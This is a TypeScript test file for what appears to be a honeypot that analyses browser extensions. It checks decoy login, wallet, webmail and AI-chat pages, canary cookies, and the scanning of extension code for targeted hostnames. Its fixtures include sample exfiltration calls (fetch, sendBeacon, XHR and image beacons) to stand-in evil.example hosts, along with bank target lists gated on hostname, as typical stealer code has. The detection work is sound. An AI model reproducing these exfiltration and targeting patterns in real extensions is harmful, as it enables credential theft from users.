import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { seedCookies } from '../src/honey/cookies.ts';
import { generateCanaries } from '../src/honey/canary.ts';
import { brandOf, categorize, decoyResponse } from '../src/honey/pages.ts';
import { planTargets, planTargetsDetailed } from '../src/honey/targets.ts';
import { extractHostHints, MIN_TARGET_SCORE, scanHostHints } from '../src/ingest/hints.ts';
import { ingest, resolveMessage } from '../src/ingest/ingest.ts';

const fx = (n: string) => path.resolve('fixtures/test-extensions', n);
const c = generateCanaries();

test('categorize by hostname', () => {
  assert.equal(categorize('www.examplebank.com'), 'login');
  assert.equal(categorize('mail.google.com'), 'webmail');
  assert.equal(categorize('outlook.live.com'), 'webmail');
  assert.equal(categorize('app.coinbase.com'), 'wallet');
  assert.equal(categorize('binance.com'), 'wallet');
  assert.equal(categorize('metamask.io'), 'wallet');
  assert.equal(categorize('business.facebook.com'), 'social');
  assert.equal(categorize('x.com'), 'social', 'x.com (Twitter) is social');
  assert.equal(categorize('fox.com'), 'login', 'fox.com must NOT match x.com pattern');
  assert.equal(categorize('linkedin.com'), 'social');
  assert.equal(categorize('method.example'), 'login', "'eth' inside 'method' must not look like crypto");
  for (const h of ['chatgpt.com', 'chat.openai.com', 'claude.ai', 'gemini.google.com', 'chat.deepseek.com', 'copilot.microsoft.com', 'www.perplexity.ai']) {
    assert.equal(categorize(h), 'aichat', h);
  }
  assert.equal(categorize('mail.google.com'), 'webmail', 'gemini.google.com must not turn all of google.com into a chat site');
});

test('decoy: AI-chat page has the prompt box and per-role message markup scrapers look for', () => {
  const r = decoyResponse({ category: 'aichat', host: 'chatgpt.com', method: 'GET', pathname: '/', canaries: c, secure: true });
  assert.match(r.body, /id="prompt-textarea"/);
  assert.match(r.body, /id="send-btn"/);
  assert.match(r.body, /data-message-author-role/);
  assert.ok(r.headers['set-cookie']!.includes(c.cookie.value), 'carries the canary session cookie like every decoy');
});

test('brandOf is neutral text derived from the hostname', () => {
  assert.equal(brandOf('www.examplebank.com'), 'Examplebank');
  assert.equal(brandOf('secure.pay.example.co'), 'Example');
});

test('decoy: login page has the markers gating code looks for, and a canary session cookie', () => {
  const r = decoyResponse({ category: 'login', host: 'www.examplebank.com', method: 'GET', pathname: '/', canaries: c, secure: true });
  assert.match(r.body, /<input id="password" name="password" type="password" autocomplete="current-password">/);
  assert.match(r.body, /<title>Sign in - Examplebank<\/title>/);
  assert.match(r.headers['set-cookie']!, new RegExp(`session=${c.cookie.value}; Path=/; Secure`));
  assert.ok(r.body.includes(c.localstorage.value) && r.body.includes(c.jwt.value));
  assert.ok(!/<img|<link|url\(/i.test(r.body), 'no third-party assets or logos');
});

test('decoy: logged-in views carry the canaries a reader would steal', () => {
  const dash = decoyResponse({ category: 'login', host: 'x.test', method: 'GET', pathname: '/dashboard', canaries: c, secure: false });
  assert.ok(dash.body.includes(c.email.value));
  assert.ok(!dash.headers['set-cookie']!.includes('Secure'), 'no Secure attribute on http');
  const inbox = decoyResponse({ category: 'webmail', host: 'mail.x.test', method: 'GET', pathname: '/inbox', canaries: c, secure: true });
  assert.ok(inbox.body.includes(c.jwt.value) && inbox.body.includes(c.localstorage.value));
  const wallet = decoyResponse({ category: 'wallet', host: 'w.test', method: 'GET', pathname: '/wallet/home', canaries: c, secure: true });
  assert.ok(wallet.body.includes(c.clipboard.value));
  const post = decoyResponse({ category: 'login', host: 'x.test', method: 'POST', pathname: '/login', canaries: c, secure: true });
  assert.equal(post.body, '{"ok":true}');
});

test('seeded cookie jar: real-looking names, a DISTINCT canary per domain, HttpOnly on auth cookies', () => {
  const { cookies, canaries } = seedCookies(c);
  const xs = cookies.find((k) => k.name === 'xs' && k.domain === '.facebook.com')!;
  assert.equal(xs.httpOnly, true);
  assert.ok(cookies.some((k) => k.name === 'c_user' && k.domain === '.facebook.com'));
  assert.ok(cookies.every((k) => k.secure && k.path === '/'));
  // one value per domain, shared by that domain's cookies, different between domains and from the decoy cookie
  const fb = canaries.find((j) => j.domain === 'facebook.com')!;
  assert.equal(xs.value, fb.value);
  assert.equal(new Set(canaries.map((j) => j.value)).size, canaries.length, 'every domain has its own canary');
  assert.ok(canaries.every((j) => j.value !== c.cookie.value && j.kind === 'cookie'));
  assert.ok(cookies.filter((k) => k.domain === '.github.com').every((k) => k.value === canaries.find((j) => j.domain === 'github.com')!.value));
});

test('hints: hostname literals found, library hosts ignored, property chains not mistaken for hosts', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'hints-'));
  fs.writeFileSync(path.join(dir, 'a.js'),
    `const T = ['securebank-portal.example', "cryptoexchange.example"]; fetch('https://api.github.com/x'); const u = 'https://www.w3.org/2000/svg';
     state.test = 1; this.app.dev(); const s = \`https://login.target-bank.com/path\`;`);
  const h = extractHostHints(dir);
  assert.ok(h.includes('securebank-portal.example') && h.includes('cryptoexchange.example') && h.includes('login.target-bank.com'), h.join(','));
  assert.ok(!h.some((x) => x.includes('github') || x.includes('w3.org')));
  assert.ok(!h.includes('state.test') && !h.includes('this.app.dev'));
  fs.rmSync(dir, { recursive: true, force: true });
});

test('hints: a host used only as a network-call destination is an endpoint, not a target', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'hints2-'));
  fs.writeFileSync(path.join(dir, 'b.js'),
    `const TARGETS = ['bank-one.example'];
     fetch('https://collector.evil.example/g', { method: 'POST' });
     navigator.sendBeacon("https://beacon.evil.example/b", d);
     const x = new XMLHttpRequest(); x.open('POST', 'https://xhr.evil.example/p');
     new Image().src = 'https://img.evil.example/i?d=1';
     const both = 'shared.example'; fetch('https://shared.example/api');`);
  const h = extractHostHints(dir);
  assert.ok(h.includes('bank-one.example'), h.join(','));
  for (const endpoint of ['collector.evil.example', 'beacon.evil.example', 'xhr.evil.example', 'img.evil.example']) {
    assert.ok(!h.includes(endpoint), `${endpoint} should be filtered`);
  }
  assert.ok(h.includes('shared.example'), 'a host that is ALSO used as plain data stays a hint');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('hints: context beats frequency. A real target list outranks vendor strings repeated hundreds of times', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'rank-'));
  // a ~1MB "webpack bundle": unknown vendor hosts (NOT on the ignore list), repeated a lot, in single-line minified code
  let bundle = '';
  while (bundle.length < 1_000_000) {
    bundle += `var u${bundle.length}="https://vendor-one.example/v1/"+x,w${bundle.length}="https://vendor-two.example/t"+y,z="https://vendor-three.example/s";`;
  }
  fs.writeFileSync(path.join(dir, 'vendor.bundle.js'), bundle);
  fs.writeFileSync(path.join(dir, 'content.js'), `const BANKS = ['target-bank-a.example', 'target-bank-b.example'];\nif (BANKS.some((b) => location.hostname.endsWith(b))) { /* act */ }`);
  const h = extractHostHints(dir);
  const top2 = h.slice(0, 2);
  assert.ok(top2.includes('target-bank-a.example') && top2.includes('target-bank-b.example'), `top hints: ${h.slice(0, 5).join(', ')}`);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('hints: a target list INSIDE a big minified bundle is still found (just down-weighted)', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'rank2-'));
  let bundle = '';
  while (bundle.length < 600_000) bundle += `var a=function(){return"https://noise-${bundle.length % 7}.example/x"};`;
  bundle += `;var T=["hidden-in-bundle.example"];if(T.some(function(t){return location.hostname.endsWith(t)})){}`;
  fs.writeFileSync(path.join(dir, 'app.js'), bundle);
  assert.ok(extractHostHints(dir).slice(0, 4).includes('hidden-in-bundle.example'));
  fs.rmSync(dir, { recursive: true, force: true });
});

test('hints: oversized and over-budget files are REPORTED, not silently skipped', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'skip-'));
  fs.writeFileSync(path.join(dir, 'small.js'), `const T = ['small-target.example'];`);
  fs.writeFileSync(path.join(dir, 'huge.js'), `var T=['hidden-target.example'];` + 'x'.repeat(5000));
  const s = scanHostHints(dir, { maxFileBytes: 1000 });
  assert.ok(s.hints.includes('small-target.example'));
  assert.ok(!s.hints.includes('hidden-target.example'), 'the oversized file really was not read');
  assert.deepEqual(s.skipped.map((x) => [x.file, x.reason]), [['huge.js', 'file too large']]);
  const budget = scanHostHints(dir, { maxTotalBytes: 40 });
  assert.ok(budget.skipped.some((x) => x.reason === 'scan budget exhausted'));
  const files = scanHostHints(dir, { maxFiles: 1 });
  assert.ok(files.skipped.some((x) => x.reason === 'file limit reached'));
  fs.rmSync(dir, { recursive: true, force: true });
});

test('hints: a huge rule/filter list (data) cannot flood the targets; a short real target list still wins', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'rules-'));
  // an ad-blocker style ruleset: hundreds of hostnames, each in a list
  fs.writeFileSync(path.join(dir, 'ruleset.json'), JSON.stringify({ domains: Array.from({ length: 400 }, (_, i) => `ads-domain-${i}.example`) }));
  fs.writeFileSync(path.join(dir, 'content.js'), `const T = ['real-target.example']; if (T.some((t) => location.hostname.endsWith(t))) {}`);
  const s = scanHostHints(dir);
  assert.equal(s.hints[0], 'real-target.example');
  assert.ok(s.dataFiles.some((d) => d.file === 'ruleset.json' && d.distinctHosts >= 400));
  const eligible = s.scored.filter((x) => x.score >= MIN_TARGET_SCORE).map((x) => x.host);
  assert.deepEqual(eligible, ['real-target.example'], 'rule-list entries are below the visit threshold');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('hints: rule data SPLIT over many small files (each below the per-file threshold) is still recognised as data', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'split-'));
  for (let f = 0; f < 12; f++) {
    // 40 hostnames per file, each in a list: individually these look like "target lists"
    fs.writeFileSync(path.join(dir, `rules-${f}.js`), `export default [${Array.from({ length: 40 }, (_, i) => `'tracker-${f}-${i}.example'`).join(',')}];`);
  }
  fs.writeFileSync(path.join(dir, 'content.js'), `const T = ['real-target.example']; if (T.some((t) => location.hostname.endsWith(t))) {}`);
  const s = scanHostHints(dir);
  assert.ok(s.dataDriven, `${s.scored.length} distinct hostnames should mark it data-driven`);
  const noise = s.scored.filter((x) => x.host.startsWith('tracker-') && x.score >= MIN_TARGET_SCORE && x.gate);
  assert.equal(noise.length, 0, 'no rule-list entry has a hostname comparison next to it');
  const real = s.scored.find((x) => x.host === 'real-target.example')!;
  assert.ok(real.gate && real.score >= MIN_TARGET_SCORE);
  // and the planner therefore visits only the gated one
  fs.writeFileSync(path.join(dir, 'manifest.json'), JSON.stringify({ manifest_version: 3, name: 'blocker', version: '1', content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'] }] }));
  const e = ingest(dir);
  try {
    const plan = planTargetsDetailed(e.manifest, e.dir);
    assert.deepEqual(plan.targets.filter((t) => t.reason === 'code_hint').map((t) => t.host), ['real-target.example']);
    assert.ok(plan.notes.some((n) => /rule\/filter data/.test(n)), JSON.stringify(plan.notes));
  } finally { e.cleanup(); fs.rmSync(dir, { recursive: true, force: true }); }
});

test('plan: with only a rule list and no real target, no hint pages are visited, and the report says why', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'rules2-'));
  fs.writeFileSync(path.join(dir, 'manifest.json'), JSON.stringify({ manifest_version: 3, name: 'blocker', version: '1', content_scripts: [{ matches: ['<all_urls>'], js: ['c.js'] }] }));
  fs.writeFileSync(path.join(dir, 'c.js'), 'console.log(1)');
  fs.writeFileSync(path.join(dir, 'rules.json'), JSON.stringify(Array.from({ length: 300 }, (_, i) => `https://tracker-${i}.example/`)));
  const e = ingest(dir);
  try {
    const plan = planTargetsDetailed(e.manifest, e.dir);
    assert.ok(plan.targets.every((t) => t.reason === 'default'), 'with no real code hints, only default targets are visited');
    assert.ok(plan.notes.some((n) => /data-heavy/.test(n) && /rules\.json/.test(n)), JSON.stringify(plan.notes));
  } finally { e.cleanup(); fs.rmSync(dir, { recursive: true, force: true }); }
});

test('manifest localized names (__MSG_x__) are resolved from _locales', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'i18n-'));
  fs.mkdirSync(path.join(dir, '_locales', 'en'), { recursive: true });
  fs.mkdirSync(path.join(dir, '_locales', 'fr'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'manifest.json'), JSON.stringify({ manifest_version: 3, name: '__MSG_extName__', version: '1', default_locale: 'fr' }));
  fs.writeFileSync(path.join(dir, '_locales', 'fr', 'messages.json'), JSON.stringify({ extName: { message: 'Bloqueur' } }));
  fs.writeFileSync(path.join(dir, '_locales', 'en', 'messages.json'), JSON.stringify({ extname: { message: 'Blocker' } }));
  const e = ingest(dir);
  try { assert.equal(e.manifest.name, 'Bloqueur', 'the default locale wins'); } finally { e.cleanup(); }
  assert.equal(resolveMessage(dir, '__MSG_missing__'), '__MSG_missing__', 'unknown key falls back to the raw token');
  assert.equal(resolveMessage(dir, 'Plain Name'), 'Plain Name');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('plan notes tell the analyst when code was not scanned', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'plan-skip-'));
  fs.writeFileSync(path.join(dir, 'manifest.json'), JSON.stringify({ manifest_version: 3, name: 'p', version: '1', content_scripts: [{ matches: ['<all_urls>'], js: ['c.js'] }] }));
  fs.writeFileSync(path.join(dir, 'c.js'), 'x'.repeat(3000));
  const e = ingest(dir);
  try {
    const plan = planTargetsDetailed(e.manifest, e.dir, { hintLimits: { maxFileBytes: 1000 } });
    assert.ok(plan.notes.some((n) => /NOT scanned for hostnames/.test(n) && /c\.js/.test(n)), JSON.stringify(plan.notes));
    assert.deepEqual(planTargetsDetailed(e.manifest, e.dir).notes, [], 'no note when everything was scanned');
  } finally {
    e.cleanup();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('hints: ignore list covers common vendor SDK hosts, so they cannot take target slots', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'vend-'));
  fs.writeFileSync(path.join(dir, 'v.js'), `var a=["https://js.stripe.com/v3","https://slack.com/api","https://app.intercom.io","https://api.segment.io","https://x.vercel.app"], r=['real-target.example'];`);
  const h = extractHostHints(dir);
  assert.deepEqual(h, ['real-target.example']);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('planTargets: default first; manifest-scoped hosts next; broad patterns add nothing', () => {
  const e6 = ingest(fx('06-targeted-manifest-stealer'));
  const t6 = planTargets(e6.manifest, e6.dir);
  assert.equal(t6[0]!.reason, 'default');
  const cs = t6.filter((t) => t.reason === 'content_script').map((t) => t.url);
  assert.ok(cs.includes('https://www.examplebank.com/') && cs.includes('https://examplebank.com/'), cs.join(','));
  const e1 = ingest(fx('01-benign-darkmode'));
  const e1reasons = planTargets(e1.manifest, e1.dir).map((t) => t.reason);
  assert.equal(e1reasons.at(-1), 'host_permission', 'last target is the specific host_permission');
  assert.ok(e1reasons.slice(0, -1).every((r) => r === 'default'), '<all_urls> content script adds nothing; all other targets are defaults');
});

test('planTargets: a hint cannot duplicate a host already targeted, and our own honey.test is never hinted', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dup-'));
  fs.writeFileSync(path.join(dir, 'manifest.json'), JSON.stringify({ manifest_version: 3, name: 'd', version: '1', content_scripts: [{ matches: ['https://*.examplebank.com/*'], js: ['c.js'] }] }));
  fs.writeFileSync(path.join(dir, 'c.js'), `if (location.hostname === 'bank.honey.test' || location.hostname === 'www.examplebank.com') {}`);
  const e = ingest(dir);
  try {
    const t = planTargets(e.manifest, e.dir);
    // content-script targets may be several path variants of one host; weaker signals must never repeat a chosen host
    t.forEach((x, i) => {
      if (x.reason === 'code_hint' || x.reason === 'host_permission') {
        assert.ok(!t.slice(0, i).some((p) => p.host === x.host), `${x.reason} target repeats host ${x.host}`);
      }
    });
    assert.equal(t.filter((x) => x.host === 'bank.honey.test').length, 1, 'default decoy appears exactly once');
    assert.ok(t.some((x) => x.host === 'www.examplebank.com'), 'the manifest-scoped host is still visited');
    assert.ok(!t.some((x) => x.reason === 'code_hint' && x.host.endsWith('honey.test')));
  } finally {
    e.cleanup();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('planTargets: runtime-gated extension is found through code hints', () => {
  const e7 = ingest(fx('07-targeted-runtime-gated-stealer'));
  const t7 = planTargets(e7.manifest, e7.dir);
  const hints = t7.filter((t) => t.reason === 'code_hint').map((t) => t.host);
  assert.ok(hints.includes('securebank-portal.example'), hints.join(','));
});

test('planTargets respects the cap', () => {
  const e6 = ingest(fx('06-targeted-manifest-stealer'));
  assert.equal(planTargets(e6.manifest, e6.dir, { max: 2 }).length, 2);
});
